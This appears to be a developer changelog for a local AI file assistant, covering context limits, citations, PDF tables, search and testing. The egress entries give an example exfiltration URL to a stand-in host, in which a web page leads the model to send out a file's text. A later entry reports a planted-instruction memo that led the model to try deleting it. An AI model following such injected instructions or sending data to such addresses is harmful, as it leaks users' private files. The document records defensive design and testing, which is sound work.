- **Deleting its own draft asked.** After outside content every delete asked,
  the workspace's too, and `delete_file` in `tools.ask` asked again. The
  workspace is Atlas's own (attached files are their own zone and still ask):
  neither asks there now, since a card for its own draft reads as a file of the
  user's. The model deleted its draft only to remake it: `create_file` may
  replace its own draft of the message, and now its result says so.
- **The CLI's ready time missed the first attempt.** When the image projector
  does not fit, llama-server is started again with images on the CPU, and that
  attempt restarted the clock: the row counted 15 s, "ready in" said 5.7 s.
- Not a rate limit: no web call failed at Exa.

## Egress: shape only (2026-12-20)

The budget (600 characters out per turn once outside content was in the chat)
and the overlap check (no 12 words in a row from a document the chat read) are
gone. The budget, even limited to chats holding a document, refused research
again in the next message: the model's own draft, read back, counted as a
document. The user's call: controlling what goes out by volume and wording is
too much restriction for a local assistant that searches the web for them.
What stays: no file path, long number or address carrying either in anything
sent out (`egress.Shape`), and the taint rule that changes outside the
workspace ask after outside content.

## Outgoing checks: addresses only (2026-12-22)

Replaces "Egress: shape only". The gate (`egress.py`) and the checks on search
queries and `read_url` questions are gone. A query goes to Exa, not to whoever
wrote a page, so a page gains little by steering one, and the checks refused
honest searches (an ISBN, an error message with a path in it). Skills and MCP
servers are the user's to install, and MCP tools ask by default.

An address is different: a page can have the model read a file and then open
`https://evil.example/?d=<its text>`, no shell needed. So `web.carried` stays, for
`read_url` and for PDF links, which this machine downloads itself: no file path,
no long number after the `?`, at most 500 characters. It is partial: a short
piece of plain text in an address gets through. The input fence and taint are the
main defence.

## A 32k window, and a prompt that leaves room in it (2026-12-22)

Qwen3.5-4B on the 4 GB card was fitted to 15,872 tokens, and the first request took
5,074 of them. A research turn overflowed, or had its document cut off.

**The context is stored at 8 bits.** Same model, same card, a ~9k-token prompt:

| Context | Tokens | GPU memory | Reading | Writing |
|---|---|---|---|---|
| 16-bit, fitted (before) | 15,872 | 3,249 MiB | 1,517/s | 42.4/s |
| 8-bit, 128 MiB margin | 28,928 | 3,250 MiB | 1,482/s | 41.9/s |
| 8-bit, 64 MiB margin (now) | 32,512 | 3,313 MiB | 1,449/s | 39.0/s (16k prompt) |
| 16-bit in RAM (`-nkvo`) | 32,768 | 2,823 MiB | 1,217/s | 12.2/s |

RAM holds the context, but every token written reads all of it across the bus. Four
door codes hidden in a 16k list were all found at 8 bits. A smaller batch (`-ub 256`)
gave the last 256 tokens and nothing else, so it stays at 512.

**The prompt is Atlas's own.** The harness's said shortened results can be retrieved
and to "work as if the full history remains available": neither is true here. Rules
said both in the prompt and in a tool's description are now said once, `calculate` and
`dates` keep only the examples that matter, and skills are listed without file paths.
First request: 5,074 tokens to 3,611, 11% of the window instead of 32%.

Shortening has a floor. Without the line "2750 with 18% tax added" the model wrote
`percent(0.18, ...)`; without a `WHERE` in the `sql` example it gave SQL to `calculate`; a
safety rule reworded to name "create, delete" seemed to make it delete more. Those went
back. Change this wording only with the live suite run several times on both versions.

**"Wrong parameters" were the window.** All 10 broken tool calls in the traces ended
with `finish_reason: length`; the other 149 were valid JSON. Strands turned the
half-written JSON into `{}`, and the model was told `path` was missing. A cut-off call is
now an overflow: trim, and write it again.

**The trimmer** counts the prompt and the tools, which it had left out, and uses
llama-server's own token count after the first call. At a fixed 3 characters a token
(really about 5) it trimmed a 32k window at 17k. What was kept of a
result can still go entirely when the turn is over the limit without it.

**The figures check** looked for sources in a history the trimmer had shortened, and sent
a finished PDF back for "71 lessons", which a page did say. It reads results as they arrive.

**The taint flag was not shared.** `taint or Taint()` replaced a flag that was not set yet
with a new one, so memory and the approval rules never learned that a page read during
the turn was outside content. Found when a flagged memo's text was saved to memory.

**Results**, Qwen3.5-4B. Live suite, thinking off: 45 of 47 before, 44 after, with 125 tool
calls instead of 166 and 16 failed instead of 27. The two PDF prompts, twice each, thinking
on: 4 of 4 finished (2 of 4 before), 37 tool calls, 1 failed, none cut off.

**Still open.**
- The searches can loop: in one earlier run of four the model wrote "I have enough
  information" and searched again, 32 times, until the 40-call limit, with no PDF.
- Links typed from memory: 5 of 29 in the last PDFs were in no result, all in one file.
- It sometimes writes a Markdown file first, then the PDF: twice the time.
- The memo with a planted instruction: 8 of 10 before and after, and in 4 of 10 the model
  tried to delete the memo. The approval card is what stops it.
- The live suite writes to the data folder in settings: its chats and memories reach the
  user's. Run it with `paths.data_dir` on a separate folder.

## Calls sent together, and sources by number (2026-12-22)

**Calls sent together.** Strands already runs the calls of one model reply at the same time;
the model decides how many it sends. The harness prompt's line about it was lost when the
prompt became Atlas's own, and is back in `HOW_TO_WORK`. llama-server needs no flag.

**Sources.** Every search numbered its results from [1], so in a turn with three searches
[1] was three pages, and the links were left to the model to copy. Now a page has one number
per chat (`IngestStore.cite`), the model writes only `[7]`, and code adds the list of links to
the answer and to a Word, PDF or Markdown document (`agent/tools/citations.py`). A number no
result had gets no link. A trimmed web result keeps its numbers and addresses.

The rule has to be in the result, not only in the prompt: moved to the prompt, 2 of 8 answers
cited; said again at the end of each search and page, 8 of 8.

Four web questions twice, thinking off, then the system design PDF, thinking on:

| | Before | Now |
|---|---|---|
| Independent calls in the first reply | 1 to 3 | 2 to 6 |
| Answers that cite | 5 of 8 | 8 of 8 |
| ... of those, with links | 3 | 8 |
| Turns where one number meant several pages | 5 of 9 | 0 of 10 |
| PDF: tool calls per reply, at most | 1 | 3 |

Live suite, once, thinking off: 45 of 47 (44 before). Failed: `draft`, `hard-summary`.

**Not added: a limit on searches.** Looping is the model's; a cap or a nudge would fit one run
and get in the way of others.

**Still open: documents.** None of the PDFs cited a source, though the tool, the prompt and
each result ask for it. In 4 of 5 PDF runs (the old version's too) the model typed links that
were in nothing it had read, some of them invented.

## The live suite runs before a merge into main, not on every push (2026-12-22)

Model regressions cannot be caught in GitHub Actions: no GPU, and a CPU run would take an hour
or more on another setup than Atlas's. A run after every change is too slow to keep up. So:

- a push to `dev` runs the offline checks only;
- before `dev` is merged into `main`, `tests/live/before_merge.py` runs the 47 tasks locally on
  a throwaway data folder and saves `benchmarks/before-merge.json`, which is committed;
- a PR into `main` fails its `live-result` check when that file is missing, is for other code
  (git's hashes of `agent`, `server`, `skills` and the lock file), or names a task as worse.

A single run varies (44 or 45 of 47, different tasks failing), so the total decides nothing:
a failed task is run five times more, and is worse only when most of those fail and it did
not already in main's saved result. Not a self-hosted runner: the laptop would have to be on
with its GPU free, and on a public repository a stranger's PR could run code on it.

## Scope: a local file assistant; the browser extension removed (2026-12-25)

**Atlas finds, reads and compares your files, answers from them, and makes new files.**
Web search and `read_url` stay as a supporting source. Working inside the browser is out.
Why files: private documents are the reason to run a model locally, while a web page is
already online; code can do the hard part (find the file, run the SQL, pull the same
fields from 20 invoices) and leave a small question for a 4B model; and the live suite
measures files, while no task ever covered a browser tab.

**Removed, not switched off.** `extension/` (4,202 lines of TypeScript), the five page
tools, the page sent with a message, page calls, form fill with the user's details and its
file cards, a video's key moments, saving a page's table, the PDF viewer's route,
`POST /chats/{id}/files/import`, and the pairing token with its route list. In the web UI:
the Extension page, "Your details", and the second and third chat layouts, which only the
side panel used. The last commit with all of it is 86a4d46.

**The guard kept its refusals and lost its exception.** Other sites and every browser
extension are refused; before, a paired one was let through. An existing `atlas.db` keeps
the columns `source`, `page_url` and `page_title`, unused.

**The live task `protected` asks for a planted file** (`suite-private.txt` in the data
folder) now that there is no pairing token; the check is the same.

## Every read can go on to the end of the file; ids stay writable (2026-12-25)

**What was unreachable.** Files made longer than one read (about 11,000 characters at 32k),
through the real readers: a Word table of 400 rows was never shown by a read, and search showed
it from the top, so rows after about 297 could not be reached; of a Word section of 120
paragraphs a read showed 35, and only search reached the rest; the end of a dense PDF page was
dropped and the next call went to the next page; the map of a 300-page PDF ended at page 28.
Excel, CSV and text already went on properly.

**A cut read names the place it stopped, by the ids already printed:** `at="b157"` (Word),
`at="t1.r298"` (a table's row, shown under its header), `at="p2.14"` (inside a PDF page). A
search that finds a table too long to show gives its header and the matching rows. Pages asked
for that did not fit are named as such: asked for 2-5 and given 2-4, the model went on from 6.
No new tool or setting, and nothing is ingested again.

**The map is of the whole file, at the same size.** Too long, the deepest headings go first,
then lines are picked evenly from first to last, and it says how many of how many it shows.

**The ids are the file's own, so that writing stays possible.** `b12` is the 12th paragraph of
the Word file, `t1.r3` the 3rd row of its 1st table, `Mar!B2` the cell: `test_read_file.py` holds
the Word ones to the file. A PDF has no such places, so its ids number the text as read. Editing
Word and other easily edited files is open again as an idea (removed 2026-12-19); PDF editing is
not: a large hosted model also needed three tries for a usable page.

**On the real model** (thinking off): four questions whose answer lies past the old cut, the last
row of the 400-row table among them, 4/4. Of the document tasks, seven were run: all passed but
`hard-summary` (one bullet per section of 16 dense pages), which varies: five runs each, 3/5 with
the old code and 4/5 with the new, too few to tell apart. The full live suite was not run.

**Left as is.** One paragraph or table row longer than a whole read is cut, and says so. A text
file that is one long line shows its first 400 characters.

**Next, not built:** columns of ruled PDF tables (empty cells vanish today, so a value cannot be
told Q1 from Q2), then search by meaning beside search by words ("refund" does not find "the
deposit is returned").

## PDF tables are rebuilt from their drawn lines (2026-12-25)

**The fault.** A PDF has no tables, only words at places. Read as text, "Copper pipe 7.25" does
not say whether 7.25 is Q1 or Q2 when one of them is empty.

**Now** `agent/ingest/pdf_tables.py` takes the lines and shaded boxes on the page, makes the grid,
and puts each word in its cell: merged headers are repeated over the columns they cover, a page
turned by 90 degrees works, and a table with lines between its columns only gets its rows from the
text. The result is a table block like Word's, split when long with its header repeated.

**When unsure it stays text**, so it is never worse than before: a grid whose lines run through
words (charts, forms), one mostly empty, one with a cell longer than 600 characters, or one where a
column of numbers would be run together. A table with no lines, or only one under its header, is text.

**Checked** on 14 real PDFs (tax forms and tables, a NIST standard, papers): no word lost, 2 to
80 ms a page. Still read as text: the ruled tax tables of the 1040 instructions. pypdfium2 only;
PyMuPDF finds tables too, but its licence (AGPL) would bind all of Atlas.

**Only PDFs are read again** (the parser number is now per type), once, scans included. The map of a
PDF also skips a running header and page numbers, which had been every page's "first line". A header
counts as the same line when only its page number changes ("Page 5 of 90"), and is looked for in the
top ten lines: with four, a NIST standard's five-line header was still the map of all its 80 pages.

## Search by words and by meaning, pictures included (2026-12-25)

**The fault.** Search matched words. "When do I get my money back" did not find "the deposit is
returned", and nothing could find a photo called `IMG_2034.jpg`.

**Measured before choosing.** 34 everyday questions reworded on purpose over 50 passages, 150
questions on personal finance (FiQA) and 150 on science claims (SciFact), 500 passages each, and 30
exact lookups (invoice and order numbers). The right passage first / in the top five:

| | everyday | finance | science | exact |
|---|---|---|---|---|
| words only, as it was | 3% / 18% | 63% / 80% | 67% / 81% | 67% / 100% |
| meaning only, EmbeddingGemma 2 | 88% / 100% | 75% / 91% | not run | 23% / 57% |
| **both, EmbeddingGemma 2** | 91% / 100% | 77% / 91% | not run | 100% / 100% |
| both, EmbeddingGemma 1 | 94% / 100% | 82% / 93% | 83% / 94% | 100% / 100% |
| both, Granite small English | 71% / 100% | 81% / 93% | 82% / 96% | 100% / 100% |

(bge-small and multilingual-e5-small, scored alone, were no better than these.) The everyday questions
were written by the same hand as the passages, so they show the kind of gain, not its size.

**EmbeddingGemma 2, because it also sees.** A little behind version 1 on text, but one model of 283 MB
puts pictures and text in the same space: 16 of 16 pictures and page images (photos, a receipt, a
handwritten note, a tax form) came first for a plain question. Apache 2.0, 100+ languages.

**Words and meaning are added up**, each on its own scale. The usual way, merging the two rankings,
let a poor word match push the right passage down (everyday, version 1: first in 47% instead of 94%).
Filler words ("the", "how") no longer count as matches: that alone took exact lookups from 67% to 100%.

**No line separates an answer from none.** Right answers score above 0.65, but the best passage for a
question the text does not answer reached 0.74. So the cut-off (0.62) only drops the clearly unrelated,
at most five are added, and the result says which were found by meaning and may not answer.

**Gentle on the machine.** Tests on several cores took this laptop to 60% CPU and 85 C. Atlas uses one
core at the lowest priority and rests half the time for files nobody is waiting for: about 4% of the
CPU. One core makes 1.6 long passages a second, four made 3.6. A question takes about 0.1 s, memory
about 300 MB. A first pass over 1,600 blocks takes around half an hour; until then words still work.

**No vector database, no new tool.** Vectors sit in the same SQLite file and are compared by plain
arithmetic. One new dependency, `tokenizers`. The model is optional and downloaded by one command.

**Left out:** meaning inside a text file (`find_files` finds the file, a search in it is by words),
pictures inside documents, scanned pages in the folders nobody has read yet, HEIC photos.
**With the real model** (Qwen3.5-4B, not the full live suite): nine questions worded unlike the text,
over an 80-page and a 90-page PDF, a Word file with a 400-row table, notes and photos. Eight were
answered right in the first run, one of them that the answer is not there. The ninth, a password's
minimum length where the text says "memorized secret", was wrong once and right in three repeats.

## Large files with the real model: what is trimmed in the middle of a turn is lost (2026-12-25)

**Finding things works.** The last page, a given page, the last section, row 347 of 400 and a table
with empty cells were all answered right, in 6 to 25 s.

**Collecting over many pages did not.** "Go through pages 1 to 60 and list every page where a person was
hurt, with the date" (six are) was never fully right in four runs. The model writes "found one on page
7" without the date, the page was then cut to its first 600 characters, and the answer said the date is
not given, left the page out or invented a date. Fixed the next day: see the entry below.

**A long chat keeps what an answer said, right or wrong.** A figure from the first answer came back in
four of four runs. So did a mistake: "fish pie" was given the wrong season in four of four, read from a
table with empty cells among five full pages; found by search, the same row was right in four of four.
The table was still whole when it was misread, so this is not the trimmer.

## Compaction keeps lines: the model gives numbers, code copies them (2026-12-26)

Code cannot know what matters in a result, and a model that rewrites it changes figures. So near the window
the model is shown the user's question and the result with its lines numbered, and answers with up to 12
numbers; code copies those lines, with their page or their table's header, in place of the rest. The stub
says which question they were picked for, so a later, different question reads the file again.

- **Per result, not a separate notes file.** The lines sit where the result was, are saved with the
  snapshot and follow the chat's branches. No title is needed: each has its question and its call.
- **Without the model** (Stop, an error, a result too long, the overflow path) lines are picked by the
  question's rarest words.
- **These calls do not count against the turn's 40.**
- **Measured** on the task above: right in 4 of 4 without thinking and 2 of 2 with it, against 0 of 4. 75 to
  101 s and 12 to 19 tool calls without thinking (before: 55 to 132 s, 11 to 21); 101 and 191 s with it.
  About 2.3 s a result, 20 s a run. Sampling changed the same day, so the gain is not proven to be all of
  this; that the needed lines were kept is seen in the traces.
- **It can pick wrong.** From a page with a menu, asked about fish pie, it kept the lentil soup row.
- **It does not fix what was misread.** The long chat was right in 1 of 3 (before: 0 of 3): fish pie's season was
  misread in the first answer in two, and once "page 12" was answered from another file without reading it.
- **Not from this:** "what is the last row" of a 401-row table was right in 4 of 6; twice the model took the
  last row it was shown for the last one. Nothing was compacted there. One earlier run was right, too few to
  say whether the sampling matters.

**Compaction is a toast, not a line in the answer.** It stays until closed. Notices in the answer are for what
is wrong with it: a limit that ended the turn (red; it was plain answer text), a source that spoke to the
assistant, figures without a source.

**Sampling is Qwen3.5's own.** Its card gives temperature 0.7 and top_p 0.8 for direct answers, 1.0 and 0.95
for thinking, and for both top_k 20, min_p 0, presence penalty 1.5. Atlas had one set (0.7, 0.95, 40, 0.05, 0),
so thinking has its own two settings now. A retry's presence penalty applies only when higher. The card warns
that a high presence penalty can mix languages; lower it first if that is seen.

## A document read and written again says the same (2026-12-26)

Asked to fill in three placeholders in a Word file, the model copied all 600 words right and the result still
looked broken: two tables became lines of text, a reader's label stood in the document, a page and more was
blank, and the work was done twice. All of it was Atlas's: what the readers print, what the converter
assumes, and what a result says.

**The reader prints Markdown, not a notation of its own.** Tables were `r2: a | b`, so a table survived only
if the row marks were copied. Now a Word table is a Markdown table, and every address stands at the end of
its line (`[b12]`, `[r4]`), where the line means the same with or without it. Bold, italic, strikethrough,
links, bullets and numbers are read too; the plain text is kept beside it for search and checks. Also read
now: text boxes, content controls, tracked insertions; a merged cell is said once. The read of that file is 3%
longer.

**A title is what looks like one.** People make titles with larger type, not heading styles. A short line at
least 1.15 times the size of the body text is a heading; before the first real heading it is a cover line,
with no section number. Bold alone is not enough: it stays bold text.

**The converter never hides, joins or renumbers what the model wrote.** Markdown drops `<Your Name>` as a tag
and `[Phone]: 98200` as a link definition, joins lines typed one under another, and Word counts a second list
on from the first. Those rules are off or corrected (`markdown.py`, `HIDING` and `tidy`); rows of `a | b`
are a table with or without its `|---|` line. The test is general: hand-made files read, copied in four ways
(with addresses, table lines or brackets lost) and written again must hold the same words and tables.

**Headings in a row are not kept together.** Each was told to stay with the next, so 37 of them moved to the
next page as one block. A heading stays with text or with a smaller heading, not with its equal. In a PDF it
starts a new page only when under 25 mm are left.

**A result says what happened, then what to do.** "already exists and was left unchanged ... To fix it, call
create_file again" was read as an error, and the finished document was made a second time. Every tool result
was rewritten to this form: the outcome first, as a fact; then one next step; a way to redo it only when
something is wrong. "Do not" is left where safety needs it: text that gives the model orders, and a call the
user declined. What a read left out is still said every time ("Still unread: ..."): without it the model
answers from the part it saw.

**What the live runs changed.** Four edit requests on hand-made files (a proposal, a club report, a lab
manual, a letter), thinking on. Four faults showed up and were fixed where they start:

- "It" in a result pointed at the wrong file, and the model said the formatting was kept. When the name was
  taken, the result now says what to tell the user: the fonts and layout are Atlas's own, the earlier file
  is kept.
- A table shown in part did not say which rows were missing, so the last row shown was taken for the last
  row. It now names the unread rows and gives the whole call for one.
- A search filled the read with rows that share one common word ("MR-") and hid the match. Of a table too
  long to show, only the rows with the most of the words are shown.
- A read that showed everything did not say so, and the model read the file eight more times. It now says
  "the whole document".

Three rounds of 12 edit runs, the last on the final code: 34 of 36 gave one complete file, made once, with
its tables. The other two were the proposal, the longest: the model typed only the first page. Once it never
got further; once it made a second file, short of one heading. In the runs that were complete it also made
small slips: a changed character, a blank cell filled in, `<Asha Rao>` left in its brackets, a link's address
written out. All of these come from typing a whole document again, and no message leads to them; copying
unchanged parts by reference, as tables already can be, would remove them. It still says at times that the
formatting was kept. The question about a long table: 1 of 3 wrong and up to 10 calls before the search
change, 3 of 3 right in 4 or 5 calls after.

## The run before the merge: a workbook's other sheets, and a hot laptop (2026-12-27)

**A read of a workbook says which sheets it left out.** Asked for March's revenue, the model read
`sales.xlsx` without naming a sheet, got January's rows, added them up and called it March: wrong in 5 of 6
runs, thinking off. The map did list all three sheets, but only the PDF, Word and text readers said "Still
unread"; the workbook reader did not. It now uses the same line whenever no sheet was named: 5 of 6 right,
and the miss says it used January. The gap is older than this week: the one earlier run of the task
(2026-12-20) passed because the model happened to ask with SQL.

**OCR uses two cores.** With no limit it took every core. CPU of the whole laptop (6 cores, 12 threads):

| | before | after |
|---|---|---|
| idle, in the live suite | 7% | 1% |
| reading a scan | 57% | 22% |

A test page takes 5.1 s instead of 3.4 (7.6 s on one core), with the same lines found. The user saw 92 C
during a live run; the temperature after the change was not measured.

**The live suite no longer indexes the user's folders.** It starts on an empty data folder, so the documents
in the allowed folders were indexed from nothing on every run and thrown away. It now starts with no
folders; the suite sets its own. In normal use the index is kept, and only new or changed files cost anything.
